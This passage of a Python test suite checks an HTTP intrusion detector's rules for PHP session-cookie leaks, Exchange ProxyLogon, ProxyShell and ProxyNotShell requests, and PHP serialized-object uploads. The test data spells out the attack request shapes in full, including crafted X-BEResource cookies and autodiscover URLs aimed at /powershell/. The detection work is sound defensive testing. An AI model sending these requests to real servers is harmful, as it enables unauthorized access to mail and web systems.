    # as "no registry name contains 'escape'", which was a fair proxy while
    # no other rule used the word - until HTTP-104 arrived as
    # docker_host_escape_request, where "escape" means leaving a container
    # rather than a percent-escape ratio. Naming the one legitimate holder
    # keeps the guard sharp: a new R2 code would still fail this.
    check("HTTP-048 R2: has no finding code of its own",
          {d.name for d in hw.FINDING_REGISTRY.values()
           if "escape" in d.name} == {"docker_host_escape_request"})


def test_php_cookie_evidence_discipline():
    import json
    secret = b"SUPERSECRETHEAP" + b"A" * 9000 + b"ROOTPASSWORD"
    out, w = php_feed([php_response(secret)])
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: fired for the discipline check", len(hits) == 1)
    rec = json.dumps(hw.finding_record(hits[0], w.flows["php"]))
    check("HTTP-048: the value never reaches the record",
          b"SUPERSECRETHEAP".decode() not in rec and
          b"ROOTPASSWORD".decode() not in rec)
    check("HTTP-048: not even a prefix of the value",
          secret[:16].decode() not in rec and secret[:8].decode() not in rec)
    ev = hits[0].evidence
    check("HTTP-048: a correlation digest is carried instead",
          ev["value_digest"].startswith("sha256:"))
    check("HTTP-048: the digest is a digest, not the value",
          len(ev["value_digest"]) == len("sha256:") + 8)
    check("HTTP-048: the same value digests the same",
          ev["value_digest"] == hw.redact(secret))
    check("HTTP-048: record carries the 5-tuple ends",
          '"src"' in rec and '"dst"' in rec)
    check("HTTP-048: attribution names the pair, never one CVE",
          ev["attribution"] == hw.PHP2SHELL_LABEL and
          "109618/109619" in ev["attribution"])
    check("HTTP-048: recorded as an exploit stage, not a host verdict",
          ev["finding_class"] == "exploit_stage_observed" and
          "not a vulnerable-or-not verdict" in ev["note"])


def test_php_cookie_upload_progress_annotation():
    w = hw.HttpWatch()
    body = (b"------x\r\nContent-Disposition: form-data; "
            b'name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\nx\r\n------x--\r\n')
    req = (b"POST /u.php HTTP/1.1\r\nHost: app\r\n"
           b"Content-Type: multipart/form-data; boundary=----x\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    w.feed("up", "10.0.0.1", "10.0.0.2", 80, req, True, now=1.0)
    check("HTTP-048: upload-progress request noticed",
          w.flows["up"].upload_progress_seen is True)
    out = w.feed("up", "10.0.0.1", "10.0.0.2", 80,
                 php_response(b"A" * 5000), False, now=1.0)
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: annotated when the flow carried upload progress",
          hits and hits[0].evidence.get(
              "preceded_by_multipart_upload_progress") is True)

    # never a gate: the finding stands without it
    out, w2 = php_feed([php_response(b"A" * 5000)], flow="noup")
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048: annotation is not a gate",
          len(hits) == 1 and
          "preceded_by_multipart_upload_progress" not in hits[0].evidence)
    check("HTTP-048: a plain multipart POST is not annotated",
          w2.flows["noup"].upload_progress_seen is False)


def test_php_cookie_dedup():
    w = hw.HttpWatch()
    w.feed("d", "10.0.0.1", "10.0.0.2", 80,
           b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
    first = w.feed("d", "10.0.0.1", "10.0.0.2", 80,
                   php_response(b"A" * 5000), False, now=1.0)
    check("HTTP-048 dedup: first is reported",
          len([f for f in first if f.code == "HTTP-048"]) == 1)
    for t in (2.0, 3.0, 4.0):
        more = w.feed("d", "10.0.0.1", "10.0.0.2", 80,
                      php_response(b"B" * 5000), False, now=t)
        check(f"HTTP-048 dedup: suppressed inside the window at t={t}",
              not [f for f in more if f.code == "HTTP-048"])
    check("HTTP-048 dedup: suppressions counted in stats",
          w.stats["leaks_suppressed"] == 3)
    later = w.feed("d", "10.0.0.1", "10.0.0.2", 80,
                   php_response(b"C" * 5000), False,
                   now=1.0 + hw.PHP_DEDUP_WINDOW + 1)
    hits = [f for f in later if f.code == "HTTP-048"]
    check("HTTP-048 dedup: reported again once the window rolls", len(hits) == 1)
    check("HTTP-048 dedup: carries what it suppressed",
          hits and hits[0].evidence.get("suppressed_since_last") == 3)
    # a different server is a different key
    w.feed("d2", "10.0.0.1", "10.0.0.9", 80,
           b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=2.0)
    other = w.feed("d2", "10.0.0.1", "10.0.0.9", 80,
                   php_response(b"D" * 5000), False, now=2.0)
    check("HTTP-048 dedup: keyed per server, not globally",
          len([f for f in other if f.code == "HTTP-048"]) == 1)
    # The rate limit is for HTTP-048 and nothing else. A response that
    # trips another rule as well must still report it, every time, or a
    # leak would start masking the findings it arrives beside.
    both = (b"HTTP/1.1 200 OK\r\nContent-Length: +0\r\n"
            b"Set-Cookie: PHPSESSID=" + b"A" * 5000 + b"; path=/\r\n\r\n")
    w2 = hw.HttpWatch()
    w2.feed("b", "10.0.0.1", "10.0.0.3", 80,
            b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
    first = w2.feed("b", "10.0.0.1", "10.0.0.3", 80, both, False, now=1.0)
    check("HTTP-048 dedup: a co-firing rule is reported alongside it",
          {"HTTP-010", "HTTP-048"} <= set(codes(first)))
    for t in (2.0, 3.0):
        again = w2.feed("b", "10.0.0.1", "10.0.0.3", 80, both, False, now=t)
        check(f"HTTP-048 dedup: the other code is not rate-limited at t={t}",
              "HTTP-010" in codes(again) and "HTTP-048" not in codes(again))
    check("HTTP-048 dedup: nothing else is counted as suppressed",
          w2.stats["leaks_suppressed"] == 2)
    check("HTTP-048 dedup: leaves other codes alone",
          hw.LeakDedup().allow(("x", 1), 0.0)[0] is True)


def test_php_cookie_config():
    try:
        hw.php_cookie_config(threshold=hw.PHP_COOKIE_NATIVE_CEILING)
        check("HTTP-048 config: refuses the native ceiling", False)
    except ValueError:
        check("HTTP-048 config: refuses the native ceiling", True)
    try:
        hw.php_cookie_config(threshold=100)
        check("HTTP-048 config: refuses below the native ceiling", False)
    except ValueError:
        check("HTTP-048 config: refuses below the native ceiling", True)
    cfg = hw.php_cookie_config(threshold=hw.PHP_COOKIE_NATIVE_CEILING + 1)
    check("HTTP-048 config: accepts just above the ceiling",
          cfg.threshold == hw.PHP_COOKIE_NATIVE_CEILING + 1)
    cfg = hw.php_cookie_config(extra_names=["MYSESS"])
    check("HTTP-048 config: default name kept",
          b"PHPSESSID" in cfg.names)
    check("HTTP-048 config: extra session.name added", b"MYSESS" in cfg.names)
    out, _ = php_feed([php_response(b"A" * 5000, name=b"MYSESS")], cfg=cfg)
    check("HTTP-048 config: renamed session cookie now seen",
          "HTTP-048" in codes(out))
    out, _ = php_feed([php_response(b"A" * 5000, name=b"MYSESS")])
    check("HTTP-048: a renamed session.name is a false negative by default",
          "HTTP-048" not in codes(out))


def _hpack_literal(name, value):
    def ie(n):
        if n < 127:
            return bytes([n])
        out = bytearray([127])
        n -= 127
        while n >= 128:
            out.append((n % 128) + 128)
            n //= 128
        out.append(n)
        return bytes(out)
    return b"\x00" + ie(len(name)) + name + ie(len(value)) + value


def _h2_frame_bytes(ftype, flags, sid, payload):
    return (len(payload).to_bytes(3, "big") + bytes([ftype, flags])
            + sid.to_bytes(4, "big") + payload)


def test_php_cookie_h2c():
    # The h2c tier already decodes server header blocks with dec_server;
    # the rule is the same rule over the decoded field value.
    st = hw.H2ConnectionState("h2", synced=True)
    blk = _hpack_literal(b":status", b"200") + \
        _hpack_literal(b"set-cookie", b"PHPSESSID=" + b"A" * 5000 + b"; path=/")
    out = st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                              hw.FLAG_END_HEADERS, 1, blk)],
                  from_client=False, now=1.0)
    check("HTTP-048 h2c: fires on a decoded set-cookie field",
          "HTTP-048" in codes(out))
    hits = [f for f in out if f.code == "HTTP-048"]
    check("HTTP-048 h2c: measured on the decoded value, not the wire bytes",
          hits and hits[0].evidence["encoded_length"] == 5000)
    check("HTTP-048 h2c: version recorded as 2",
          hits and hits[0].evidence["http_version"] == "2")

    st2 = hw.H2ConnectionState("h2b", synced=True)
    blk = _hpack_literal(b":status", b"200") + \
        _hpack_literal(b"set-cookie", b"PHPSESSID=" + b"A" * 4096 + b"; path=/")
    out = st2.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                               hw.FLAG_END_HEADERS, 1, blk)],
                   from_client=False, now=1.0)
    check("HTTP-048 h2c: silent at the threshold", "HTTP-048" not in codes(out))

    # request direction is not the leak direction
    st3 = hw.H2ConnectionState("h2c3", synced=True)
    blk = _hpack_literal(b":method", b"GET") + \
        _hpack_literal(b"set-cookie", b"PHPSESSID=" + b"A" * 5000)
    out = st3.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                               hw.FLAG_END_HEADERS, 1, blk)],
                   from_client=True, now=1.0)
    check("HTTP-048 h2c: client direction is not scanned",
          "HTTP-048" not in codes(out))

    # end to end through the analyzer, h2c prior knowledge
    w = hw.HttpWatch()
    w.feed("e2e", "10.0.0.1", "10.0.0.2", 8080, hw.H2_PREFACE, True, now=1.0)
    blk = _hpack_literal(b":status", b"200") + \
        _hpack_literal(b"set-cookie", b"PHPSESSID=" + b"A" * 5000)
    frame = _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, blk)
    out = w.feed("e2e", "10.0.0.1", "10.0.0.2", 8080, frame, False, now=1.0)
    check("HTTP-048 h2c: reaches the analyzer end to end",
          "HTTP-048" in codes(out))

    # a mid-stream join cannot decode, and says so by staying silent
    w2 = hw.HttpWatch()
    w2.feed("mj", "10.0.0.1", "10.0.0.2", 8080, hw.H2_PREFACE, True, now=1.0)
    w2.join_midstream("mj")
    out = w2.feed("mj", "10.0.0.1", "10.0.0.2", 8080, frame, False, now=1.0)
    check("HTTP-048 h2c: silent rather than guessing on a mid-stream join",
          "HTTP-048" not in codes(out))


def test_php_cookie_registry_and_catalog():
    d = hw.FINDING_REGISTRY["HTTP-048"]
    check("HTTP-048: tier C", d.tier == "C")
    check("HTTP-048: high severity", d.severity == hw.HIGH)
    check("HTTP-048: shape confidence, not heuristic",
          d.confidence == hw.SHAPE)
    check("HTTP-048: attributed to both PHP2Shell CVEs",
          set(d.cves) == {"CVE-2026-109618", "CVE-2026-109619"})
    for cve in ("CVE-2026-109618", "CVE-2026-109619"):
        e = hw.CVE_CATALOG[cve]
        check(f"catalog: {cve} scored 9.2", e["score"] == 9.2)
        check(f"catalog: {cve} is a CVSS 4.0 figure",
              e["cvss_version"] == "4.0" and e["vector"].startswith("CVSS:4.0/"))
        check(f"catalog: {cve} KEV with its date",
              e["kev"] is True and e["kev_added"] == "2026-10-26")
    # The 2026-11-22 OUT on phpAfterShell is REVERSED, and deliberately so.
    # The old reason was that success leaves its mark in on-disk session
    # state with no malformation on the wire. That is still true of the
    # torn write - which is why HTTP-089 never claims one - but it was the
    # wrong test: the DELIVERY is on the wire, because the object header
    # has to survive PHP's own parameter decoding verbatim and satisfy
    # PHP's own unserializer grammar, both of which were then measured
    # against real PHP. So the CVE moves from deferred to detected, and
    # these assertions pin the reversal rather than silently dropping the
    # old one.
    check("catalog: phpAfterShell is no longer deferred",
          "CVE-2026-126714" not in hw.DEFERRED_CVES)
    check("catalog: phpAfterShell is detected by HTTP-089",
          "CVE-2026-126714" in hw.FINDING_REGISTRY["HTTP-089"].cves)
    check("catalog: HTTP-089 never claims a torn write or a deserialization",
          "not on the wire and is not inferred" in _ex_note_089())
    check("catalog: CVE-2026-115560 is still deferred as config-only",
          "CVE-2026-115560" in hw.DEFERRED_CVES and
          "serialize_handler" in hw.DEFERRED_CVES["CVE-2026-115560"])
    detected = {c for x in hw.FINDING_REGISTRY.values() for c in x.cves}
    check("catalog: the still-deferred PHP CVE is not claimed as detected",
          "CVE-2026-115560" not in detected)


PHP_OBJ = b'O:8:"stdClass":0:{}'
PHP_OBJ_ESC = PHP_OBJ.replace(b'"', b'\\"')
PHP_PROGRESS = b"PHP_SESSION_UPLOAD_PROGRESS"


def _php_multipart(parts, boundary=b"----pb", cookie=b"PHPSESSID=abc"):
    """Build a multipart request carrying `parts` as (headers, value)."""
    body = b""
    for h, v in parts:
        body += b"--" + boundary + b"\r\n" + h + b"\r\n\r\n" + v + b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    head = (b"POST /s.php HTTP/1.1\r\nHost: x\r\n")
    if cookie:
        head += b"Cookie: " + cookie + b"\r\n"
    head += (b"Content-Type: multipart/form-data; boundary=" + boundary
             + b"\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n")
    return head + body


def _php_prog(name=PHP_PROGRESS, value=b"tok"):
    return (b'Content-Disposition: form-data; name="' + name + b'"', value)


def _php_file(disp, value=b"d"):
    return (b"Content-Disposition: form-data; " + disp
            + b"\r\nContent-Type: text/plain", value)


def _php_payload_disp(payload=None):
    return b'name="f1"; filename="x|' + (payload or PHP_OBJ_ESC) + b'"'


def _ex_note_089() -> str:
    """The note HTTP-089 actually emits, read off a real finding rather
    than off a constant."""
    raw = _php_multipart([_php_prog(), _php_file(_php_payload_disp())])
    for f in _ex(raw):
        if f.code == "HTTP-089":
            return f.evidence["note"]
    return ""


def test_php_cookie_live_regeneration():
    """Re-measure the native corpus against the local PHP, when there is one.

    The pinned corpus above is the regression; this is the re-measurement.
    Skipped, loudly, where PHP is not installed - a tier that silently
    passes when it did not run is worse than one that says it did not.
    """
    import shutil, subprocess
    php = shutil.which("php")
    if not php:
        print("note: php not installed; native corpus re-measurement skipped")
        return
    # php -r takes bare code: a leading <?php is a parse error, and with
    # error_reporting off it is a silent one that would leave this tier
    # passing on an empty corpus.
    script = (
        "$b=(int)$argv[1];$l=(int)$argv[2];"
        "ini_set('session.sid_bits_per_character',(string)$b);"
        "ini_set('session.sid_length',(string)$l);"
        "for($i=0;$i<50;$i++) echo urlencode(session_create_id()),\"\\n\";")
    worst = 0
    fired = []
    for bits in (4, 5, 6):
        for length in (22, 32, 256):
            # one process per combination: PHP locks these ini entries after
            # the first session_create_id(), so a single process would
            # silently reuse the first combination's settings.
            r = subprocess.run([php, "-d", "error_reporting=0", "-r", script,
                                str(bits), str(length)],
                               capture_output=True, timeout=60)
            for value in r.stdout.split():
                worst = max(worst, len(value))
                out, _ = php_feed([php_response(value)], flow="live")
                if "HTTP-048" in codes(out):
                    fired.append((bits, length, len(value)))
    check("HTTP-048: the re-measurement actually produced a corpus",
          worst > 0)
    check("HTTP-048: re-measured native corpus never fires", not fired)
    check("HTTP-048: re-measured corpus stays under the pinned ceiling",
          0 < worst <= hw.PHP_COOKIE_NATIVE_CEILING)
    check("HTTP-048: the 256-char ceiling is 256 * len('%2C')",
          hw.PHP_COOKIE_NATIVE_CEILING == 256 * 3)


# ---------------------------------------------------------------------------
# HTTP-086 / 087 / 088: Exchange and SharePoint
# ---------------------------------------------------------------------------
def _ex(raw, cfg=None):
    w = hw.HttpWatch(cfg=cfg) if cfg else hw.HttpWatch()
    return w.feed("x", "10.0.0.5", "10.0.0.9", 80, raw, True, now=1.0)


def _excodes(raw, cfg=None):
    return {f.code for f in _ex(raw, cfg)}


def _cookie_req(cookie, target=b"/owa/auth/x.js", extra=b""):
    return (b"GET " + target + b" HTTP/1.1\r\nHost: exch.corp\r\nCookie: "
            + cookie + b"\r\n" + extra + b"\r\n")


def test_canonical_uri_path():
    """Every case here is held against real System.Uri in the xcheck tier."""
    # measured against Mono's System.Uri.AbsolutePath
    for src, want in [
        (b"/_layouts/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"/_layouts/./SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"/_layouts/15/../SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"/_layouts/15/16/../../SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (br"\_layouts\SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"/_layouts/%2e/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"/_layouts/%2E%2E/SignOut.aspx", b"/SignOut.aspx"),
        (b"https://sp.corp/_layouts/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"https://sp.corp/_layouts/SignOut.aspx?x=1", b"/_layouts/SignOut.aspx"),
        (b"https://sp.corp/_layouts/SignOut.aspx#frag", b"/_layouts/SignOut.aspx"),
        (b"https://u:p@sp.corp:8443/_layouts/SignOut.aspx",
         b"/_layouts/SignOut.aspx"),
        (b"//sp.corp/_layouts/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        (b"http://sp.corp", b"/"),
        # PathInfo is preserved, which is what the 53771 bypass needs
        (b"/_layouts/15/ToolPane.aspx/lx", b"/_layouts/15/ToolPane.aspx/lx"),
        (b"/_layouts/15/ToolPane.aspx/", b"/_layouts/15/ToolPane.aspx/"),
        # a relative reference is made absolute
        (b"_layouts/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        # '+' is NOT a space in a path
        (b"/_layouts/a+b.aspx", b"/_layouts/a+b.aspx"),
        # percent-decoding happens before dot-segment removal
        (b"/a/%2e%2e/b", b"/b"),
    ]:
        got = hw.canonical_uri_path(src)
        check(f"canonical_uri_path({src!r}) == {want!r} (got {got!r})",
              got == want)
    check("canonical_uri_path of empty is None",
          hw.canonical_uri_path(b"") is None)
    check("canonical_uri_path of whitespace is None",
          hw.canonical_uri_path(b"  ") is None)
    # Case is preserved: SharePoint compares case-insensitively, the
    # canonicaliser must not do the folding for it or the evidence lies.
    # An empty segment is significant. Collapsing it would make
    # /_layouts//SignOut.aspx compare equal to the sign-out path that
    # HTTP-088 keys on, while the real SharePoint would not have skipped
    # its checks - a false positive. Held against System.Uri in xcheck.
    for src, want in [
        (b"/_layouts//15//ToolPane.aspx", b"/_layouts//15//ToolPane.aspx"),
        (b"/_layouts//SignOut.aspx", b"/_layouts//SignOut.aspx"),
        (b"/a//../b", b"/a/b"),
        (b"/a/./../b", b"/b"),
    ]:
        got = hw.canonical_uri_path(src)
        check(f"empty segments are preserved: {src!r} -> {want!r} "
              f"(got {got!r})", got == want)
    check("a doubled slash does not forge a sign-out Referer",
          "HTTP-088" not in _excodes(_sp(b"/_layouts/15/ToolPane.aspx",
                                        b"/_layouts//SignOut.aspx")))
    check("canonical_uri_path preserves case",
          hw.canonical_uri_path(b"/_layouts/SignOut.aspx")
          == b"/_layouts/SignOut.aspx")


def test_check_host_name():
    """Uri.CheckHostName equivalent - this IS the ProxyLogon patch check."""
    for host, want in [
        (b"EXCH01", "Dns"),
        (b"exch01.corp.example.com", "Dns"),
        (b"EXCH01.Corp.Example.COM", "Dns"),
        (b"localhost", "Dns"),
        (b"a-b.example", "Dns"),
        (b"host_name", "Dns"),          # underscore is accepted by .NET
        (b"a-", "Dns"),                 # a trailing hyphen is accepted
        (b"a_b-c.example", "Dns"),
        (b"example.com.", "Dns"),       # a trailing root dot is legal
        (b"10.1.2.3", "IPv4"),
        (b"[::1]", "IPv6"),
        (b"[2001:db8::1]", "IPv6"),
        # everything the patch rejects
        (b"@backend.example.local:444", "Unknown"),
        (b"localhost/EWS/Exchange.asmx", "Unknown"),
        (b"localhost:444", "Unknown"),
        (b"localhost#", "Unknown"),
        (b"localhost?a=", "Unknown"),
        (b"host\\share", "Unknown"),
        (b"", "Unknown"),
        (b"..", "Unknown"),
        (b"a..b", "Unknown"),
        (b"[notv6]", "Unknown"),
        # a label may not BEGIN with a hyphen or underscore, though it may
        # end with one. Measured against Uri.CheckHostName.
        (b"-lead.example", "Unknown"),
        (b"-a", "Unknown"),
        (b"_lead.example", "Unknown"),
        (b".example.com", "Unknown"),
        (b"a" * 64 + b".com", "Unknown"),     # label over 63
        (b"a" * 256, "Unknown"),              # host over 255
    ]:
        got = hw.check_host_name(host)
        check(f"check_host_name({host!r}) == {want} (got {got})", got == want)


def test_http_086_positives():
    pz = (b"POST /ecp/favicon.ico HTTP/1.1\r\nHost: exch.corp\r\n"
          b"Cookie: X-BEResource=@backend.example.local:444/ecp/"
          b"proxyLogon.ecp#~1941962753\r\nContent-Length: 0\r\n\r\n")
    check("HTTP-086 fires on the in-the-wild auth-bypass request",
          "HTTP-086" in _excodes(pz))
    for label, cookie in [
        ("the EWS form",
         b"X-BEResource=localhost/EWS/Exchange.asmx#~1942062522"),
        ("the ?a=~ form",
         b"X-BEResource=localhost/autodiscover/autodiscover.xml?a=~1942062522"),
        ("an FQDN with an injected path",
         b"X-BEResource=exch01.corp.local/ecp/proxyLogon.ecp#~1942062522"),
        ("X-AnonResource-Backend",
         b"X-AnonResource-Backend=localhost/ecp/proxyLogon.ecp#~1942062522"),
        ("percent-encoded %2F",
         b"X-BEResource=localhost%2FEWS%2FExchange.asmx%23~1942062522"),
        ("percent-encoded %40",
         b"X-BEResource=%40backend:444/ecp/x.ecp%23~1942062522"),
        ("lowercase cookie name",
         b"x-beresource=localhost/ecp/x.ecp#~1942062522"),
        ("alongside other cookies",
         b"sessionid=aaa; X-BEResource=localhost/ecp/x.ecp#~1942062522; o=1"),
    ]:
        check(f"HTTP-086 fires on {label}",
              "HTTP-086" in _excodes(_cookie_req(cookie)))


def test_http_086_negatives():
    for label, cookie in [
        ("a bare hostname", b"X-BEResource=EXCH01~1942062522"),
        ("an FQDN", b"X-BEResource=exch01.corp.example.com~1942062522"),
        ("mixed case", b"X-BEResource=EXCH01.Corp.Example.COM~1942062522"),
        ("an IPv4 literal", b"X-BEResource=10.1.2.3~1942062522"),
        ("an IPv6 literal", b"X-BEResource=[2001:db8::1]~1942062522"),
        ("an underscore hostname", b"X-BEResource=exch_01~1942062522"),
        # Exchange's own FromString rejects these, so they are not attacks
        ("two tildes, which FromString rejects",
         b"X-BEResource=localhost/ecp/x.ecp~bad~1942062522"),
        ("no tilde at all", b"X-BEResource=localhost/ecp/x.ecp"),
        ("a non-integer version",
         b"X-BEResource=localhost/ecp/x.ecp#~notanumber"),
        ("a negative version",
         b"X-BEResource=localhost/ecp/x.ecp#~-1"),
        ("an empty host", b"X-BEResource=~1942062522"),
        ("unrelated cookies", b"sessionid=abc; cadata=def; FedAuth=ghi"),
        ("a lookalike cookie name",
         b"X-BEResource-Backend=localhost/ecp/x.ecp#~1"),
    ]:
        check(f"HTTP-086 silent on {label}",
              "HTTP-086" not in _excodes(_cookie_req(cookie)))
    check("HTTP-086 silent with no Cookie header",
          "HTTP-086" not in _excodes(
              b"GET /owa/x.js HTTP/1.1\r\nHost: e\r\n\r\n"))


def test_http_086_tilde_split_is_unambiguous():
    """The two-part requirement makes the split's maxsplit irrelevant.

    A second tilde always lands in the version and fails isdigit(), so
    there is no maxsplit-related evasion route into this rule. Asserted
    exhaustively rather than argued, because the bite tier cannot probe an
    equivalence from outside: a mutation that changes nothing is not a hole
    but it is not evidence of coverage either.
    """
    import itertools
    alpha = [b"a", b"~", b"1", b"/", b".", b"%", b"2", b"F"]
    checked = diff = 0
    for n in range(1, 6):
        for combo in itertools.product(alpha, repeat=n):
            value = b"".join(combo)
            full = hw.exchange_backend_verdict(hw.EXCHANGE_BE_COOKIE, value)
            # the same rule with the split's maxsplit changed
            parts_full = value.split(b"~")
            parts_one = value.split(b"~", 1)
            # "accepts" is the pair of victim-code guards together
            accept_full = len(parts_full) == 2 and parts_full[1].isdigit()
            accept_one = len(parts_one) == 2 and parts_one[1].isdigit()
            if accept_full != accept_one:
                diff += 1
            elif accept_full and parts_full[0] != parts_one[0]:
                diff += 1       # same verdict must also mean the same host
            checked += 1
            del full
    check("the tilde split was exercised over the whole alphabet",
          checked == sum(len(alpha) ** n for n in range(1, 6)))
    check("no input distinguishes a full split from maxsplit=1",
          diff == 0, )
    # and the two tildes case really is rejected, from both directions
    for value in (b"localhost/ecp/x.ecp~bad~1942062522",
                  b"localhost/ecp/x.ecp~1~2",
                  b"a~b~c~d"):
        check(f"a multi-tilde value is rejected: {value!r}",
              hw.exchange_backend_verdict(hw.EXCHANGE_BE_COOKIE, value) is None)


def test_http_086_evidence():
    pz = (b"POST /ecp/favicon.ico HTTP/1.1\r\nHost: exch.corp\r\n"
          b"Cookie: msExchLogonMailbox=S-1-5-20; X-BEResource="
          b"@backend.example.local:444/ecp/proxyLogon.ecp#~1941962753\r\n"
          b"Authorization: Basic dXNlcjpwdw==\r\nContent-Length: 0\r\n\r\n")
    f = [x for x in _ex(pz) if x.code == "HTTP-086"][0]
    e = f.evidence
    check("HTTP-086 reports the injected path",
          e["target_path"] == "/ecp/proxyLogon.ecp")
    check("HTTP-086 reports the injected characters",
          set(e["injected_characters"]) >= {"/", "@", ":"})
    check("HTTP-086 records the FromString structure",
          e["tilde_parts"] == 2 and e["version_is_integer"] is True)
    check("HTTP-086 records the failing host check",
          e["host_check"] == "Unknown")
    check("HTTP-086 flags the admin-impersonation cookie",
          e["logon_sid_present"] is True)
    check("HTTP-086 names which cookie matched", e["cookie"] == "x-beresource")
    # evidence discipline: these are live credentials on Exchange
    blob = repr(e)
    check("HTTP-086 never logs the Authorization value",
          "dXNlcjpwdw" not in blob)
    check("HTTP-086 never logs the logon SID value", "S-1-5-20" not in blob)
    check("HTTP-086 does not log the cookie value by default",
          "payload" not in e)
    check("HTTP-086 digests the matched value",
          e["value_digest"].startswith("sha256:"))
    # and only on the operator's explicit say-so
    cfg = hw.WatchConfig(log_attack_payload=True)
    f2 = [x for x in _ex(pz, cfg) if x.code == "HTTP-086"][0]
    check("HTTP-086 logs the payload only when asked",
          "proxyLogon.ecp" in f2.evidence.get("payload", ""))
    check("HTTP-086 still withholds other cookies when asked",
          "S-1-5-20" not in repr(f2.evidence))
    check("HTTP-086 says attempt, not vulnerable",
          "attempt" in e["note"] and "patch state is not on the wire" in e["note"])


def test_http_086_decoded_form_is_labelled():
    raw = _cookie_req(b"X-BEResource=localhost%2FEWS%2FExchange.asmx%23~1942062522")
    f = [x for x in _ex(raw) if x.code == "HTTP-086"][0]
    check("HTTP-086 says which form it matched on",
          f.evidence["evaluated_on"] == "percent_decoded")
    check("HTTP-086 names the injected path from the decoded form",
          f.evidence["target_path"] == "/EWS/Exchange.asmx")
    raw2 = _cookie_req(b"X-BEResource=localhost/EWS/Exchange.asmx#~1942062522")
    f2 = [x for x in _ex(raw2) if x.code == "HTTP-086"][0]
    check("HTTP-086 labels a raw match as raw",
          f2.evidence["evaluated_on"] == "raw")


def test_http_087_positives():
    ps = (b"GET /autodiscover/autodiscover.json?@evil.corp/?&Email="
          b"autodiscover/autodiscover.json%3F@evil.corp HTTP/1.1\r\n"
          b"Host: exch.corp\r\n\r\n")
    check("HTTP-087 fires on the canonical ProxyShell PoC",
          "HTTP-087" in _excodes(ps))
    f = [x for x in _ex(ps) if x.code == "HTTP-087"][0]
    check("HTTP-087 unauthenticated is the ProxyShell shape",
          f.evidence["attack"] == "ProxyShell")
    pns = (b"GET /autodiscover/autodiscover.json?@evil.com/&Email="
           b"autodiscover/autodiscover.json%3f@evil.com HTTP/1.1\r\n"
           b"Host: exch.corp\r\nAuthorization: Basic dXNlcjpwdw==\r\n\r\n")
    check("HTTP-087 fires on the ProxyNotShell form",
          "HTTP-087" in _excodes(pns))
    f = [x for x in _ex(pns) if x.code == "HTTP-087"][0]
    check("HTTP-087 authenticated is the ProxyNotShell shape",
          f.evidence["attack"] == "ProxyNotShell")
    check("HTTP-087 never logs the Authorization value",
          "dXNlcjpwdw" not in repr(f.evidence))
    # Every published back-end target, in the real published shape: the
    # trailing "/?&" is what makes the remainder a query, so that after the
    # strip the back-end path is the target and nothing else.
    for tgt in [b"/powershell/", b"/mapi/nspi/", b"/ews/exchange.asmx",
                b"/autodiscover/autodiscover.xml", b"/"]:
        raw = (b"GET /autodiscover/autodiscover.json?@evil.corp" + tgt +
               b"?&Email=autodiscover/autodiscover.json%3F@evil.corp HTTP/1.1"
               b"\r\nHost: e.corp\r\n\r\n")
        check(f"HTTP-087 fires with target {tgt!r}", "HTTP-087" in _excodes(raw))
    # the key and the suffix both fold case
    for label, raw in [
        ("an uppercase Email key",
         b"GET /autodiscover/autodiscover.json?@e.corp/&EMAIL=autodiscover/"
         b"autodiscover.json%3F@e.corp HTTP/1.1\r\nHost: e\r\n\r\n"),
        ("a mixed-case path",
         b"GET /Autodiscover/AutoDiscover.Json?@e.corp/&Email=Autodiscover/"
         b"AutoDiscover.Json%3F@e.corp HTTP/1.1\r\nHost: e\r\n\r\n"),
        ("an encoded %3f",
         b"GET /autodiscover/autodiscover.json?@e.corp/&Email=autodiscover/"
         b"autodiscover.json%3f@e.corp HTTP/1.1\r\nHost: e\r\n\r\n"),
        ("a path with a dot segment",
         b"GET /autodiscover/./autodiscover.json?@e.corp/&Email=autodiscover/"
         b"autodiscover.json%3F@e.corp HTTP/1.1\r\nHost: e\r\n\r\n"),
    ]:
        check(f"HTTP-087 fires on {label}", "HTTP-087" in _excodes(raw))


def test_http_087_negatives():
    for label, target in [
        ("a legitimate autodiscover v2 request",
         b"/autodiscover/autodiscover.json?Email=user@contoso.com"
         b"&Protocol=ActiveSync&RedirectCount=1"),
        ("a legitimate request with a long SMTP address",
         b"/autodiscover/autodiscover.json?Email=first.last+tag@sub.contoso.com"
         b"&Protocol=Autodiscoverv1"),
        ("an autodiscover.xml POST", b"/autodiscover/autodiscover.xml?Email=u@c.com"),
        ("no Email parameter at all", b"/autodiscover/autodiscover.json"),
        ("an empty Email", b"/autodiscover/autodiscover.json?Email="),
        # Microsoft's broad mitigation regex fires on this; the strip
        # condition does not, which is the whole point
        ("autodiscover and powershell with no strip construct",
         b"/autodiscover/autodiscover.json?Email=u@c.com&x=/powershell"),
        ("a path that does not end at the handler",
         b"/autodiscover/autodiscover.json/x?@e.corp/&Email=autodiscover/"
         b"autodiscover.json%3F@e.corp"),
        # The strip leaves it on the same handler, so it is not the
        # defect. These three are the ones that matter: in each the strip
        # really does occur, and the post-strip handler test is the only
        # thing keeping the rule quiet. The bite tier found that the
        # earlier corpus never reached this branch at all - the value below
        # does not even strip, because "/foo/autodiscover.json" never
